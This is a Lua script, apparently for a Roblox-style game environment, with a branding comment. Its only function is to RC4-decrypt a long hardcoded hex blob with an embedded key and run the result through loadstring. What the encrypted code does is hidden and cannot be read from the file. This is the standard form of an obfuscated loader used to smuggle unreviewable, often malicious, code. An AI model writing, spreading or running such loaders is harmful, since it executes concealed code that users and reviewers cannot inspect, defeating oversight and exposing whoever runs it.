--[[ ⚓ El Capitan on top ]]
local k="93beecb0c9d163fc9bad09d664b999f3f73d05976beca0492eb5c8f854f3bf34"
local d="92fa35346d3275dba3ce8d1771338327dee7cabdb816879a0cbf97cdab598e90f72aae98b96f294d0a8a6b338ec52bf888bc44d12202ce2dc6e1cbd2b731d5535cdc53804a5104e20db62663a7842b2413528e356d5ea78b211aa795afae751b64e14e5fe45a14683e7666757296d590601acd5fb509faaa40a9493d9d314560989917f45fc06f4593f405bcf19c5268f3b4708e218dfe91e8c0939d3a05836b7028811f6d7d44ece822167d4e9651d67715eda3fec03d4015ffb7c6534cd90cc4fd389bf6211ce388f0912e710d4d3467e3df6d229c5cccacc0910ed3f6738428a8fe9d2b015a76f593b029e6d3f115a81d3452e755afae4bcc75eaa32853572faedf76ac292ac1849053c8440ca464b2d46406765c93b7381ff7a438327cbf32046749fd1ea051515f0f5b3a37d33a7cc9446b296e38436645cf91b34c857bbaff1ebc6b4ec14bd04dc1e2acc73d7c86ce5b680feec1661624111fd4e6b6f71e8ea57eee4ef3adcdfc9e0172cec50ddfff587eedaaf0a62804784d75b245585202aad993a995351c9c582c8bddc12371f57fa5904f87f7e273fff7b313846852b486a8dfbaaae566ca4ba1a3"
local function hx(s)
  local r={}
  for i=1,#s,2 do r[#r+1]=tonumber(s:sub(i,i+1),16) end
  return r
end
local function rc4(key,data)
  local S={}
  for i=0,255 do S[i]=i end
  local j=0
  for i=0,255 do
    j=(j+S[i]+key[i%#key+1])%256
    S[i],S[j]=S[j],S[i]
  end
  local out={}
  local i,j=0,0
  for n=1,#data do
    i=(i+1)%256
    j=(j+S[i])%256
    S[i],S[j]=S[j],S[i]
    local t=(S[i]+S[j])%256
    out[n]=string.char(bit32.bxor(data[n],S[t]))
  end
  return table.concat(out)
end
local kb=hx(k)
local db=hx(d)
local src=rc4(kb,db)
local fn,err=loadstring(src)
if not fn then error(err) end
fn()
